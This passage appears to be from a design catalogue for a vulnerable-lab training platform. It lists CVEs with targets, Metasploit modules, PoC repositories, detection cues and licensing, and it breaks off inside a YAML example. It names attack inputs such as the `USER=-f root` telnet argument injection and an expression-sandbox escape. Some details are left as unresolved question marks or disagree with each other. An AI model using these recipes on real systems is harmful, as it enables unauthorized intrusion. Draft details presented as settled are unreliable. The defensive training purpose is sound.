- **Target:** `vulhub/gitlab:13.10.1` (1 GB, 4 GB RAM, slow boot).
- **Exploit:** upload a crafted image as an unauthenticated user; MSF `exploit/multi/http/gitlab_exif_rce` (BSD-3); Vulhub `poc.py` (MIT).
- **Blast radius:** RCE as `git`; no crash. Heavy image; same resource caveat as 4.5.
- **Patch / detect:** 13.10.3; ExifTool child process from `gitlab-workhorse`, DjVu uploads, `exiftool` command lines.
- **Legal:** GitLab CE MIT; Vulhub MIT; MSF BSD-3.

#### `jira-ssti` — CVE-2019-11581

- **CVSS / KEV:** 9.8 / KEV 2022-03-07.
- **Affected / published:** Jira Server/Data Center 4.4.0–7.6.13, 7.7.0–7.13.4, 8.0.0–8.0.2, 8.1.0–8.1.1, 8.2.0–8.2.2; fixed 7.6.14, 7.13.5, 8.0.3, 8.1.2, 8.2.3; published 2019-08-09.
- **Class:** SSTI in the Contact Administrators / Send Bulk Mail actions (CWE-94).
- **Lesson:** a contact form that renders a template is an RCE surface.
- **Target:** `vulhub/jira:8.1.0`; requires a Jira trial license and SMTP configuration for the mail path. That setup is the reason it is Tier 3.
- **Exploit:** a Velocity template in the contact form; the Nuclei template and public write-ups exist; MSF does not have a dedicated module.
- **Blast radius:** RCE in the Jira JVM; mail configuration can send to a lab SMTP container only.
- **Patch / detect:** 8.3.4; template markers in the contact form, `Velocity` evaluation in logs.
- **Legal:** Jira proprietary; local evaluation only.

#### `coldfusion-fileread` — CVE-2023-26360

- **CVSS / KEV:** 8.6 / KEV 2023-03-15.
- **Affected / published:** ColdFusion 2018 ≤ Update 15, 2021 ≤ Update 5, 2023 ≤ Update 1; fixed 2018u16/2021u6/2023u2; published 2023-03-23.
- **Class:** Improper access control leads to arbitrary file read and, with the admin password file, RCE (CWE-284).
- **Lesson:** a file read becomes RCE when the file holds the admin secret.
- **Target:** `vulhub/coldfusion:2018.0.15` (proprietary; 632 MB).
- **Exploit:** MSF `exploit/multi/http/adobe_coldfusion_rce_cve_2023_26360` and `auxiliary/gather/adobe_coldfusion_fileread_cve_2023_26360` (BSD-3).
- **Blast radius:** file read then RCE; no crash. 2 GB.
- **Patch / detect:** 2018u16; reads of `password.properties`, `CFIDE` requests, `coldfusion` child processes.
- **Legal:** ColdFusion proprietary; local evaluation only. Do not redistribute the image.

#### `teamcity-agent` — CVE-2026-136858

- **CVSS / KEV:** 9.1 / KEV 2026-12-10.
- **Affected / published:** TeamCity < 2026.1.7, < 2026.2.3, < 2026.3; published 2026-12-02.
- **Class:** Agent-registration auth bypass: an unauthenticated client presents an existing agent ID with a different token and is treated as that agent (CWE-639).
- **Lesson:** agent identity is a trust boundary; a token is not an identity.
- **Target:** official `jetbrains/teamcity-server`, pinned to the last vulnerable 2026.1.x build, + `teamcity-agent`; requires accepting the evaluation license.
- **Exploit:** register a rogue agent, receive build jobs, read build parameters/secrets. No public full PoC found; the CVE record and vendor advisory describe the handshake. Effort is in building a legitimate agent and instrumenting the registration.
- **Blast radius:** can displace a real agent and receive secrets; in the lab, only the lab agent. No crash.
- **Patch / detect:** 2026.1.7; detection is a second agent with the same ID but a different token, `of the existing agent, but different authorization token` in logs.
- **Legal:** TeamCity proprietary; evaluation only.

#### `teamcity-rce` — CVE-2026-63077

- **CVSS / KEV:** 9.8 / KEV 2026-08-05.
- **Affected / published:** TeamCity < 2026.1.3, < 2025.11.7; published 2026-07-27.
- **Class:** Unauthenticated RCE via the agent polling protocol (CWE-502/CWE-94).
- **Lesson:** the agent polling protocol is a remote execution API with a thin auth layer.
- **Target:** official TeamCity, pinned to the last vulnerable 2025.11.x build, + an agent; evaluation license.
- **Exploit:** MSF `exploit/multi/http/jetbrains_teamcity_rce_cve_2026_63077` (BSD-3). The Nuclei template writes a JSP, so use it only in the lab.
- **Blast radius:** RCE on the server; 4 GB.
- **Patch / detect:** 2026.1.3/2025.11.7; agent polling anomalies, a new JSP in the webroot.
- **Legal:** as above.

#### `n8n-expression` — CVE-2025-68613

- **CVSS / KEV:** 9.9 / KEV 2026-03-11.
- **Affected / published:** n8n 0.211.0–1.120.3 and 1.121.0; fixed 1.120.4, 1.121.1, 1.122.0; published 2025-12-19.
- **Class:** Expression sandbox escape via `this.constructor.constructor` (CWE-913).
- **Lesson:** an expression sandbox must be proven, not assumed; `this` is the escape.
- **Target:** `vulhub/n8n` or `n8nio/n8n`; authenticated (create an owner account).
- **Exploit:** create a workflow with an expression that reaches `process`; MSF `exploit/multi/http/n8n_workflow_expression_rce` (BSD-3).
- **Blast radius:** RCE as the n8n user; no crash.
- **Patch / detect:** 1.120.4; expressions containing `constructor`, `process`, `require`; workflow saves by a new user.
- **Legal:** n8n Sustainable Use License (not OSI); local lab use is allowed, redistribution is not. Check the license before bundling.

#### `langflow-validate` — CVE-2025-3248

- **CVSS / KEV:** 9.8 / KEV 2025-05-05.
- **Affected / published:** Langflow < 1.3.0; published 2025-04-07.
- **Class:** Unauthenticated code injection in `/api/v1/validate/code` (CWE-94).
- **Lesson:** a code-validation endpoint is an execution endpoint.
- **Target:** `vulhub/langflow` (1.2.x).
- **Exploit:** POST Python code to the validate endpoint; MSF `exploit/multi/http/langflow_unauth_rce_cve_2025_3248` (BSD-3).
- **Blast radius:** RCE in the Langflow container; 1 GB.
- **Patch / detect:** 1.3.0; `validate/code` requests with `exec`/`eval`, a new process.
- **Legal:** Langflow MIT; Vulhub MIT.

#### `telnetd-user` — CVE-2026-24061

- **CVSS / KEV:** 9.8 / KEV 2026-01-26.
- **Affected / published:** GNU InetUtils through 2.7; fixed 2.8; published 2026-01-21.
- **Class:** `telnetd` passes `USER` from the environment to `login`; `USER=-f root` bypasses authentication (CWE-88/CWE-287).
- **Lesson:** environment variables are argv in disguise.
- **Target:** `debian:bookworm-slim` + `inetutils-telnetd` (2.4 in bookworm, inside the affected range); a tiny image.
- **Exploit:** a raw telnet negotiation with `USER=-f root`; ~50 lines, no public PoC needed.
- **Blast radius:** root shell in the container; no crash. The lesson is *argument injection through environment variables*, and *telnet still exists in embedded devices*.
- **Patch / detect:** 2.8; `USER=-f` in telnet negotiations, a root login with no password.
- **Legal:** InetUtils GPL-3.0.

#### `http2-rapid-reset` — CVE-2023-44487

- **CVSS / KEV:** 7.5 / KEV 2023-10-10.
- **Affected / published:** HTTP/2 servers (nginx, Apache, Tomcat, Go net/http, etc.) before their late-2023 patches; published 2023-10-10.
- **Class:** `RST_STREAM` flood creates and cancels streams faster than the server frees resources (CWE-400).
- **Lesson:** flow-control resets are cheaper than requests; resource accounting is a security control.
- **Target:** `nginx:1.24` with HTTP/2 + TLS; a second container runs the attacker.
- **Exploit:** a custom HTTP/2 client (Python `h2`, MIT) opens streams and resets them. This is a DoS lab: the target's CPU/memory must be capped, and the attacker must be capped too.
- **Blast radius:** the target becomes unresponsive; the container can OOM. Host safety depends on cgroup limits and the internal network. This is the Tier 3 reference for the DoS test.
- **Patch / detect:** nginx 1.25.3+/1.24.0? (the `keepalive_requests`/limit patches), Apache 2.4.58, Tomcat 10.1.14/9.0.83; detection is a high rate of `RST_STREAM` frames per connection, `http2_max_concurrent_streams` exhaustion.
- **Legal:** nginx BSD-2; Python h2 MIT.

#### `ingress-nginx` — CVE-2025-1974

- **CVSS / KEV:** 9.8 / not in KEV (2026.12.11).
- **Affected / published:** ingress-nginx < 1.11.5 / < 1.12.1; published 2025-03-24.
- **Class:** An unauthenticated pod on the cluster network can send a config to the admission webhook and inject an nginx directive, leading to RCE in the controller (CWE-94).
- **Lesson:** an admission webhook is a cluster-admin path; configuration is code.
- **Target:** a `kind` cluster with ingress-nginx 1.11.4; requires a container runtime that can run kind (Podman rootless works with `kind`? kind needs Docker/Podman; Podman provider is supported).
- **Exploit:** the "IngressNightmare" chain; public PoCs exist. Effort L because of the cluster.
- **Blast radius:** cluster-level RCE; not a desktop lab. Keep it in a dedicated kind cluster, no host mounts.
- **Patch / detect:** 1.11.5/1.12.1; admission-review requests with `nginx.ingress.kubernetes.io/configuration-snippet`, controller process spawning a shell.
- **Legal:** ingress-nginx Apache-2.0; kind Apache-2.0.

#### `java2shell` — CVE-2026-114938 (conditional)

- **CVSS / KEV:** 8.1 (NVD v3.1), 9.2 (Calif v4), 9.8 (Red Hat) / not in KEV (2026.12.11).
- **Affected / published:** OpenJDK 17.0.6+, 21, 25, 27 on x86-64 with AVX-512 VBMI; fixed 17.0.21.1, 21.0.13.1, 25.0.5.1, 27.0.1.1; published 2026-11-17.
- **Class:** Heap out-of-bounds write in the AVX-512 Base64 decoder intrinsic; a malformed tail makes the store mask all-ones and writes 62 bytes past the buffer (CWE-787).
- **Lesson:** JIT intrinsics are attack surface; a 'safe' language still runs hand-written assembly.
- **Target:** an affected Temurin 21.0.13 build (pin the exact tag after testing) with the public `Base64Trigger`; the patched control is 21.0.13.1. **Host gate:** the lab is hidden unless `/proc/cpuinfo` has `avx512f avx512bw avx512vbmi bmi2`.
- **Exploit:** the public PoC is a bounded trigger, not a product RCE: it prints `REPRODUCED` when 62 bytes past offset 50 are overwritten. Calif holds back the application chains; there is no public Jenkins/Keycloak exploit. The lab teaches JIT intrinsics, heap layout, and the Heartbleed-style leak, not a shell.
- **Blast radius:** the JVM may crash; that is the expected outcome. 512 MB, 1 CPU. No RCE claim in the UI.
- **Patch / detect:** fixed JDK; mitigation `-XX:-UseBASE64Intrinsics`; detection is a JVM crash in `Base64.decode` with a malformed padded input, or the flag missing from `JAVA_OPTS`.
- **Legal:** OpenJDK GPL-2.0 with Classpath Exception; the Calif PoC is copyrighted, so reimplement the 30-line trigger and cite the write-up.

#### Recent niche labs — table only

These fit the same schema but do not earn a full block. Most are authenticated, need a product-specific setup, or teach a narrow lesson. They are still useful as a "current threats" elective, and several are in Vulhub, so the build cost is low.

| CVE | CVSS / KEV | Product | Class | Target | Effort | Verdict |
|---|---|---|---|---|---|---|
| CVE-2025-24367 | 8.8 / — | Cacti | Authenticated graph-creation argument injection → RCE | `vulhub/cacti` | M | Tier 3: post-auth, fiddly setup |
| CVE-2025-13780 | 9.1 / — | pgAdmin 4 ≤ 9.10 | Authenticated restore-tool command injection | `dpage/pgadmin4:9.10` + Postgres | S–M | Tier 3: needs a login and a DB |
| CVE-2025-32966 | 9.8 / — | DataEase < 2.10.8 | Authenticated JDBC/H2 RCE | `vulhub/dataease` | M | Tier 3: good chain with 49001 |
| CVE-2025-49001 | 9.8 / — | DataEase < 2.10.10 | JWT auth bypass | `vulhub/dataease` | S | Tier 3: pair with 32966 |
| CVE-2025-67303 | 7.5 / — | ComfyUI-Manager < 3.38 | Config manipulation | `vulhub/comfyui` | S | Tier 3 niche: AI tooling |
| CVE-2026-40281 | 10.0 / — | Gotenberg ≤ 8.30.1 | ExifTool argument injection via PDF metadata | `vulhub/gotenberg` | S | Tier 3 niche: metadata-to-shell |
| CVE-2026-31816 | 9.1 / — | Budibase ≤ 3.31.4 | Auth bypass via webhook path | `vulhub/budibase` | S | Tier 3: low-code auth bypass |
| CVE-2026-34197 | 8.8 / KEV 2026-04-16 | ActiveMQ Classic | Jolokia JMX-HTTP code injection | `vulhub/activemq` | S–M | Tier 3: message-queue admin surface |
| CVE-2026-25253 | 8.8 / — | OpenClaw < 2026.1.29 | Cross-site WebSocket hijacking → gateway control | `vulhub/openclaw` | M | Tier 3 niche: AI agent gateway |
| CVE-2026-27944 | 9.8 / — | Nginx UI < 2.3.3 | Unauthenticated backup download + key disclosure | `vulhub/nginx-ui` | S | Tier 3: infra UI, secrets in backup |
| CVE-2026-25887 | 7.2 / — | Chartbrew | MongoDB dataset query RCE | `vulhub/chartbrew` | M | Tier 3 niche: BI tool |
| CVE-2025-32432 | 10.0 / KEV 2026-03-20 | CraftCMS | Yii class injection → RCE | `vulhub/craftcms` | M | Tier 3: CMS RCE |
| CVE-2025-54068 | 9.8 / KEV 2026-03-20 | Laravel Livewire ≤ 3.6.3 | Component property hydration → RCE | `vulhub/livewire` | S | Tier 3: Laravel ecosystem |
| CVE-2026-97229 | 10.0 / KEV 2026-10-29 | GitLab CE/EE 19.2–19.4 | CI/CD regex compiler RCE | `vulhub/gitlab:19.4.1` | L | Tier 3: heavy, current KEV |

**Rule for this table:** a lab enters it only if it has a public, reproducible target (Vulhub or an official image) and a PoC or a clear advisory recipe. The ones without a public target were screened out in §6.

### 5.2 Windows and network

Windows labs share one provisioning story: a user-supplied ISO, an unattend file, a host-only libvirt network with no forward, a qcow2 snapshot, and a resource cap. They are all Tier 3 because they are VM-heavy and because the ISO is not redistributable.

#### `eternalblue` — CVE-2017-0144 (MS17-010)

- **CVSS / KEV:** 8.8 / KEV 2022-02-10.
- **Affected / published:** Windows Vista SP2 through Server 2016, SMBv1 enabled; published 2017-03-17 (MS17-010, 2017-03-14).
- **Class:** SMBv1 pool corruption in `srv.sys` (CWE-122); the Equation Group exploit is the canonical implementation.
- **Lesson:** a 2017 worm still matters wherever SMBv1 lives.
- **Target:** Metasploitable3 Windows Server 2008 R2, or a Windows 7 SP1 VM. MS3 is the easier path: it is built to be vulnerable and its scripts are BSD-style. The Windows ISO is user-supplied.
- **Exploit:** MSF `exploit/windows/smb/ms17_010_eternalblue` (BSD-3) and `auxiliary/scanner/smb/smb_ms17_010`. Public standalone ports exist, but MSF is the reference.
- **Blast radius:** kernel RCE; an unpatched target can BSOD. Snapshot before the run; revert after. No bridged adapter.
- **Patch / detect:** MS17-010/KB4013389; detection is SMBv1 negotiate, the MSF scanner, `srv.sys` crash dumps, DoublePulsar artifacts. Mitigation: disable SMBv1.
- **Legal:** Windows ISO is evaluation-only and not redistributable; MS3 BSD-style.

#### `bluekeep` — CVE-2019-0708

- **CVSS / KEV:** 9.8 / KEV 2021-11-03.
- **Affected / published:** Windows 7, Server 2008 R2, Server 2008 (RDP); published 2019-05-16.
- **Class:** Use-after-free in `termdd.sys` reached pre-auth via RDP channel binding (CWE-416).
- **Lesson:** pre-auth RDP is a kernel attack surface; a scanner is not a proof.
- **Target:** Windows 7 SP1 or Server 2008 R2 VM with RDP enabled. MS3's 2008 R2 may work; verify the RDP service and build.
- **Exploit:** MSF `auxiliary/scanner/rdp/cve_2019_0708_bluekeep` and `exploit/windows/rdp/cve_2019_0708_bluekeep_rce`. The exploit is unreliable and can BSOD; the scanner is the safe proof.
- **Blast radius:** BSOD/reboot. Snapshot; no shared clipboard/USB; host-only network.
- **Patch / detect:** KB4499175; detection is the MSF scanner, RDP pre-auth channel binds, `termdd` crashes. Mitigation: NLA, patch, restrict 3389.
- **Legal:** as above.

#### `smbghost` — CVE-2020-0796

- **CVSS / KEV:** 10.0 / KEV 2022-02-10.
- **Affected / published:** Windows 10 1903/1909 and Server 1903/1909; published 2020-03-12.
- **Class:** Integer overflow in SMBv3.1.1 compression (CWE-190); the public exploit is a crash/DoS, not a reliable RCE.
- **Lesson:** compression length arithmetic is memory safety; a crash proves DoS, not RCE.
- **Target:** Windows 10 1909 VM. The evaluation ISO is no longer offered; user-supplied only.
- **Exploit:** [chompie1337/SMBGhost_RCE_PoC](https://github.com/chompie1337/SMBGhost_RCE_PoC) (**no license** — reference only); MSF `exploit/windows/smb/cve_2020_0796_smbghost` and the local module. The scanner sends a compressed packet that can crash the target.
- **Blast radius:** BSOD/reboot. Snapshot; destructive-only.
- **Patch / detect:** KB4551762; detection is a compressed SMB3 packet with a bad length, a `srv2.sys` crash, build 18363.418 vs .720. Mitigation: disable SMBv3 compression.
- **Legal:** as above.

#### `zerologon` — CVE-2020-1472

- **CVSS / KEV:** 10.0 (Microsoft/exploit) / NVD v3.1 5.5 / KEV 2021-11-03. Use the vendor score; do not quote NVD alone.
- **Affected / published:** Windows Server 2008 R2–2019 domain controllers; published 2020-08-17.
- **Class:** AES-CFB8 with an all-zero IV and a predictable session key lets an attacker authenticate as the machine account (CWE-330).
- **Lesson:** a strong cipher with a fixed IV is broken; protocol composition matters.
- **Target:** Server 2019 evaluation VM promoted to a DC, or Server 2016. One DC + one attacker container is enough.
- **Exploit:** [dirkjanm/CVE-2020-1472](https://github.com/dirkjanm/CVE-2020-1472) (**no license** — reference only) and Secura's `zerologon_tester.py`; Impacket (modified Apache license) for the DCSync follow-up. MSF `auxiliary/admin/dcerpc/cve_2020_1472_zerologon` (BSD-3).
- **Blast radius:** resets the DC machine account; can break the domain. Snapshot; revert. No production domain.
- **Patch / detect:** KB4571729 + enforcement mode; detection is a flood of NetrServerAuthenticate3 failures, event 4742? (machine account changes), a DC machine password reset. Mitigation: patch and enforce.
- **Legal:** Windows Server eval 180 days, user-supplied.

#### `printnightmare` — CVE-2021-34527

- **CVSS / KEV:** 8.8 / KEV 2021-11-03.
- **Affected / published:** Windows with the Print Spooler service; published 2021-07-01.
- **Class:** The spooler loads a driver from a user-controlled path with SYSTEM privileges (CWE-269/CWE-94).
- **Lesson:** a privileged service that loads user files is a local-to-SYSTEM path.
- **Target:** Server 2019 evaluation VM with the spooler enabled; one VM.
- **Exploit:** [ly4k/PrintNightmare](https://github.com/ly4k/PrintNightmare) (MIT) or [cube0x0/CVE-2021-1675](https://github.com/cube0x0/CVE-2021-1675) (no license — reference only); MSF `exploit/windows/dcerpc/cve_2021_1675_printnightmare` (BSD-3) and Impacket.
- **Blast radius:** SYSTEM code execution; the spooler can crash. Snapshot.
- **Patch / detect:** KB5004945; detection is a `AddPrinterDriverEx` RPC with a UNC path, a new driver DLL in `spool/drivers`, `spoolsv.exe` loading a user path. Mitigation: disable the spooler where not needed.
- **Legal:** as above.

#### `petitpotam` — CVE-2021-36942

- **CVSS / KEV:** 7.5 / KEV 2021-11-03.
- **Affected / published:** Windows LSA/EFS RPC; published 2021-08-12.
- **Class:** NTLM coercion: `EfsRpcOpenFileRaw` makes a victim authenticate to an attacker-controlled host (CWE-287).
- **Lesson:** coercion plus relay is an authentication-protocol attack, not a password attack.
- **Target:** Server 2019 DC + AD CS (for the ESC8 relay) — two roles, one VM if AD CS is installed on the DC (lab only).
- **Exploit:** [topotam/PetitPotam](https://github.com/topotam/PetitPotam) (**no license** — reference only) + Impacket `ntlmrelayx` (modified Apache license); MSF `auxiliary/scanner/dcerpc/petitpotam` (BSD-3). The full chain needs AD CS HTTP enrollment.
- **Blast radius:** domain takeover in the lab; no crash. Snapshot.
- **Patch / detect:** KB5005413 + disable EFSRPC; detection is EFSRPC calls from a non-EFS client, NTLM auth to a relay, AD CS certificate issuance to a machine account. Mitigation: require SMB signing/LDAP signing, disable EFSRPC.
- **Legal:** as above.

#### `metasploitable2` and `metasploitable3`

- **What they are:** Metasploitable2 is an Ubuntu 8.04 VM with dozens of vulnerable services (vsftpd, Samba, UnrealIRCd, distcc, Tomcat, Mutillidae). Metasploitable3 is a Packer/Vagrant build of Windows Server 2008 R2 and Ubuntu 14.04.
- **Use:** a "network basics" lab and a source of Windows targets. MS2 is small (~1 GB) and boots in QEMU; MS3 needs 65 GB disk and 4.5 GB RAM ([requirements](https://github.com/rapid7/metasploitable3)), and its Windows build needs a user-supplied ISO.
- **License:** Metasploitable2 is BSD/GPLv2; Metasploitable3 is BSD-style. The Windows ISO is not covered.
- **Verdict:** Tier 3 bundle, not a CVE lab. Use MS2 for the first network module; use MS3 only if the user already has the ISO.

### 5.3 Router and Wi-Fi

#### `wps-pixie-dust` — no CVE

- **Class:** WPS PIN method uses low-entropy nonces; an attacker captures M1–M3 and brute-forces the PIN offline (Pixie Dust, Bongard 2014).
- **Target:** hostapd with WPS in a `mac80211_hwsim` pair, patched to use a weak/fixed nonce. This is a *deliberately vulnerable implementation*, not a stock OpenWrt image: stock hostapd is not guaranteed vulnerable. Say so in the lab.
- **Runtime:** host helper (`mac80211_hwsim` + netns), not rootless Podman. See `research/network-isolation.md` §5.2 for the hwsim lab design.
- **Tools:** `pixiewps` (GPL-3.0-or-later), `reaver` (GPL-2.0; verify), `OneShot` (AGPL-3.0 — do not bundle). The app can invoke distro packages.
- **Blast radius:** no crash; WPS lockout is possible on real hardware, not in the simulator. The host radio must be a hwsim radio, never the internal adapter.
- **Patch / detect:** disable WPS, or use a strong random nonce; detection is WPS M1–M3 exchanges from an unknown MAC, WPS lockouts, `pixiewps` success. There is no vendor patch for old routers; the mitigation is "turn WPS off".
- **Value:** high. It teaches a protocol weakness, not a CVE string, and it is still deployed ([NetRise 2025](https://www.netrise.io/hubfs/Pixie-Dust-Report.pdf) found most tested devices unpatched; [Help Net Security](https://www.helpnetsecurity.com/2025/09/17/many-networking-devices-are-still-vulnerable-to-pixie-dust-attack/)).
- **Legal:** tools GPL/AGPL as noted; no firmware redistribution.

#### `krack` — CVE-2017-13077 family

- **CVSS / KEV:** 6.8 (v3.0) / not in KEV.
- **Affected / published:** WPA2 clients and APs; published 2017-10-17.
- **Class:** Key reinstallation during the 4-way handshake resets the nonce, enabling replay/decryption (CWE-323).
- **Target:** the `krackattacks-scripts` modified hostapd + a wpa_supplicant client over `mac80211_hwsim`, or two real adapters. The scripts need `nohwcrypt` (a global module parameter) and root; this is the highest-risk host modification in the catalog. Run it on a dedicated test host or a VM with USB Wi-Fi passthrough.
- **Exploit:** `krack-test-client.py` (the repo has no license file; treat the Python as reference-only; hostapd is BSD-3). The lab can reimplement the four-message test using the hostapd control interface.
- **Blast radius:** no crash, but the host Wi-Fi stack is modified (`nohwcrypt`) and needs a reboot to restore. The internal adapter must never be used; hwsim radios only.
- **Patch / detect:** WPA2 patches from 2017; detection is repeated message 3 retransmits, nonce reuse, `krack-test-client` output. Mitigation: patch clients/APs, disable 802.11r where not needed.
- **Value:** high for understanding WPA2, but the host risk and hardware dependency keep it Tier 3.
- **Legal:** hostapd BSD-3; scripts unlicensed.

#### `realtek-sip` — CVE-2022-27255

- **CVSS / KEV:** 9.8 / not in KEV.
- **Affected / published:** Realtek eCos RSDK 1.5.7p1 and MSDK 4.9.4p1; published 2022-08-01.
- **Class:** Stack buffer overflow in the SIP ALG SDP rewrite (CWE-121).
- **Target:** an affected router firmware image under FirmAE/QEMU, or real hardware. The firmware is vendor media; no public redistributable image. The PoC repo [infobyte/cve-2022-27255](https://github.com/infobyte/cve-2022-27255) is GPL-3.0 and includes firmware analysis plus exploits.
- **Blast radius:** crash/reboot or RCE on the router; on real hardware it can brick. Lab only with an emulated image and a snapshot; never a real router.
- **Patch / detect:** Realtek SDK update; detection is a SIP INVITE with an oversized `m=audio` SDP line, the service disappearing, a watchdog reboot. Mitigation: disable the SIP ALG.
- **Value:** medium. The emulation effort is high and the vulnerable firmware is hard to obtain; the *fingerprint* lesson is already in the proof pack.
- **Legal:** firmware EULA; GPL-3 PoC; no redistribution.

#### Older router auth bypasses — survey

These are the "still in a cupboard" bugs. They are worth a page in the briefing, but not a lab: the firmware is proprietary, there is no public emulation recipe, and the PoC runs against real hardware. The table records the screening so the decision is auditable.

| CVE | CVSS / KEV | Product | Class | Why not a lab |
|---|---|---|---|---|
| CVE-2021-32030 | 9.8 / KEV 2025-06-02 | ASUS GT-AC2900, Lyra Mini | Auth bypass in the admin app | Hardware-only; the firmware is not redistributable and no FirmAE profile exists. |
| CVE-2025-2492 | 9.2 (v4) / — | ASUS AiCloud routers | Improper authentication → function execution | A PoC exists ([murrez/ASUS-AiCloud-RCE](https://github.com/murrez/ASUS-AiCloud-RCE), no license), but the target is hardware. |
| CVE-2023-1389 | 8.8 / KEV 2023-05-01 | TP-Link Archer AX21 | Command injection in the web UI | Firmware emulation is theoretically possible, but the image is not redistributable and the result is fragile. |
| CVE-2019-17621 | 9.8 / — | D-Link DIR-859 | UPnP `/gena.cgi` command injection | FirmAE-style emulation only; the vendor firmware is EOL and not redistributable. |
| CVE-2018-10561 | 9.8 / — | Dasan GPON routers | Auth bypass via `?images` | Mirai exploited it; the firmware is not publicly redistributable and the device is EOL. |
| CVE-2017-17215 | 8.8 / — | Huawei HG532 | UPnP command injection | Mirai exploited it; firmware-only, no emulation recipe. |

**What the learner still gets.** A one-page case study per row: the request, the auth check that was skipped, the Mirai/KEV context, and the mitigation (disable UPnP, disable remote admin, replace the device). The proof-only pack can fingerprint these safely; the lab cannot host them.

#### `openwrt-qemu` — platform

- **What:** the official OpenWrt x86-64 combined image in QEMU with two virtio NICs, host-only. It provides LuCI, dnsmasq, firewall, UPnP and a realistic router filesystem.
- **Use:** teach router recon, default credentials, UPnP exposure, and firmware upgrade/downgrade. It is **not** a Wi-Fi lab: QEMU has no 802.11 emulation. WPS/KRACK need hwsim or hardware.
- **Effort:** S. Value: low on its own, high as a base for router labs.
- **Legal:** OpenWrt GPL-2.0; official images.

### 5.4 BLE

#### `fastpair-simulator` — platform

- **What:** a Google Fast Pair provider and seeker implemented with [Bumble](https://github.com/google/bumble) (Apache-2.0) over its TCP/virtual transport. No radio, no root, no container privilege. One process advertises the Fast Pair service, the other acts as the phone.
- **Why:** it makes WhisperPair and TTLock reproducible without buying earbuds or a lock. It is the BLE equivalent of `mac80211_hwsim` for Wi-Fi.
- **Effort:** S–M. Value: medium (enabler).
- **Legal:** Bumble Apache-2.0.

#### `whisperpair` — CVE-2025-36911

- **CVSS / KEV:** 7.1 (NVD v3.1) / not in KEV.
- **Affected / published:** Google Fast Pair accessories with a logic error in key-based pairing; published 2026-01-15 (CVE), research 2026.
- **Class:** The accessory accepts a key-based pairing request while not in pairing mode, allowing an adjacent attacker to bind an account key / impersonate a device (CWE-287/CWE-358).
- **Target:** the `fastpair-simulator` with the vulnerable behavior (accept a pairing request outside pairing mode, reuse a nonce, skip the state predicate). The reference toolkit [KULeuven-COSIC/WhisperPair](https://github.com/KULeuven-COSIC/WhisperPair) is CC-BY-4.0 for the repo, but `toolkit-server/package.json` says `UNLICENSED`; it also requires a real adapter and a real accessory. Use it as protocol documentation, not as the lab target.
- **Exploit:** Bumble GATT writes that follow the Fast Pair key-based pairing flow; the lab's proof is that the simulated accessory accepts and stores the attacker's account key, then reports the pairing as legitimate.
- **Blast radius:** none physical; the simulator is a process. On real hardware, the attack can hijack audio; the lab never targets real devices.
- **Patch / detect:** accessory firmware with a pairing-state predicate and nonce checks; detection is a key-based pairing outside pairing mode, a new account key, an unexpected `Model ID`/`BleAddress` pair. Mitigation: update firmware; don't leave accessories in pairing mode.
- **Value:** high: current, protocol-level, no crash. It is the flagship BLE lab.
- **Legal:** CC-BY-4.0 repo, code UNLICENSED; Bumble Apache-2.0.

#### `ttlock-ble` — CVE-2026-112345

- **CVSS / KEV:** 8.6 (v4) / 8.1 (v3.1) / not in KEV.
- **Affected / published:** TTLock Android app < 9.8.260718 and associated lock firmware; published 2026-10-26.
- **Class:** A hard-coded static AES key encrypts the per-pairing session key; a passive BLE capture decrypts it and forges lock commands (CWE-321/CWE-798).
- **Target:** a Bumble GATT lock simulator that implements the documented pairing exchange with a `defaultKey`. There is no public firmware or PoC code; the researcher's write-up ([damiri.fr](https://damiri.fr/en/cve/CVE-2026-112345)) describes the frames.
- **Exploit:** capture the two pairing frames (the simulator logs them), decrypt with the known key, recover `aesKeyStr`, then forge an unlock/add-card command. The lab must generate its own key and label it as a reproduction, not the vendor's key.
- **Blast radius:** none physical; the simulator is a process. On a real lock, unauthorized access; the lab never uses one.
- **Patch / detect:** per-device key derivation and rotation; detection is a pairing exchange with a repeated key, an unlock from an unknown phone, a new access code. Mitigation: firmware update; don't pair in public.
- **Value:** medium: the protocol is simple, but the lab is a simulation, not the vendor firmware.
- **Legal:** no public code; implement our own simulator; cite the researcher.

#### Rejected BLE labs

- **KNOB (CVE-2019-9506):** requires custom Nordic firmware on two dongles to manipulate the key-length negotiation; no software-only path. Reject.
- **SweynTooth (CVE-2019-19194 family):** PoCs run on nRF52 DK hardware against specific SDKs; emulation is not practical. Reject.
- **BLESA (no CVE):** the paper describes BLE reconnection spoofing, but no public PoC or reusable test harness. A reading-only lesson, not a lab. Reject.

---

## 6. Reject list

| Lab | CVE / date | Why rejected |
|---|---|---|
| **Exchange ProxyLogon / ProxyShell** | CVE-2021-26855 (2021-03-03), CVE-2021-34473 (2021-07-14) | Needs Windows Server + Active Directory + Exchange 2019 CU8, 16 GB+ RAM, hours of install, and a user-supplied ISO. It is KEV and famous, but it is not disposable and not one-click. Keep it as a written case study, not a lab. |
| **Next.js Windows RCE** | CVE-2026-75604 (2026-09-01) | The bug is Windows-filesystem-specific; a Linux container cannot reproduce it, and Windows containers are not supported by rootless Podman. A Windows VM lab would teach the VM, not the bug. |
| **xz-utils backdoor** | CVE-2024-3094 (2024-03-29) | Not exploitable in a running system: the payload is injected at build time and only triggers in a patched OpenSSH build. It is a supply-chain reading lesson, not an interactive lab. |
| **ASUS AiCloud** | CVE-2025-2492 (2025-04-18) | The PoC exists, but the target is router firmware with no public emulation recipe and no redistributable image. Hardware-only. |
| **TP-Link Archer AX21** | CVE-2023-1389 (2023-03-15) | Command injection in the router's web UI; firmware emulation is possible with FirmAE but not packaged, and the vendor firmware is not redistributable. Hardware-only for a reliable lab. |
| **KNOB** | CVE-2019-9506 (2019-08-14) | Hardware/firmware attack; no software-only reproduction. |
| **SweynTooth** | CVE-2019-19194 family (2020) | Requires nRF52 DK boards and vendor SDKs; not reproducible in the app. |
| **BLESA** | no CVE (2020 paper) | No CVE and no public PoC; a paper, not a lab. |

---

## 7. `lab.yaml` schema

The schema has one job: make it impossible to describe a lab that can reach the host. Isolation is not a note in a README; it is a required field with a validator.

### 7.1 Complete example (Log4Shell)

```yaml
apiVersion: stryker.lab/v1
kind: Lab

metadata:
  id: log4shell
  title: "Log4Shell: a log line becomes a JNDI fetch"
  cves: ["CVE-2021-44228"]
  cvss: 10.0
  cvss_version: "3.1"
  kev: true
  kev_added: 2021-12-10
  published: 2021-12-10
  category: web
  tier: 1
  difficulty: beginner
  effort: S
  educational_value: high
  summary: >
    An attacker-controlled string reaches a Log4j lookup; the JVM fetches a
    remote object over LDAP and instantiates it. The lab proves the fetch, the
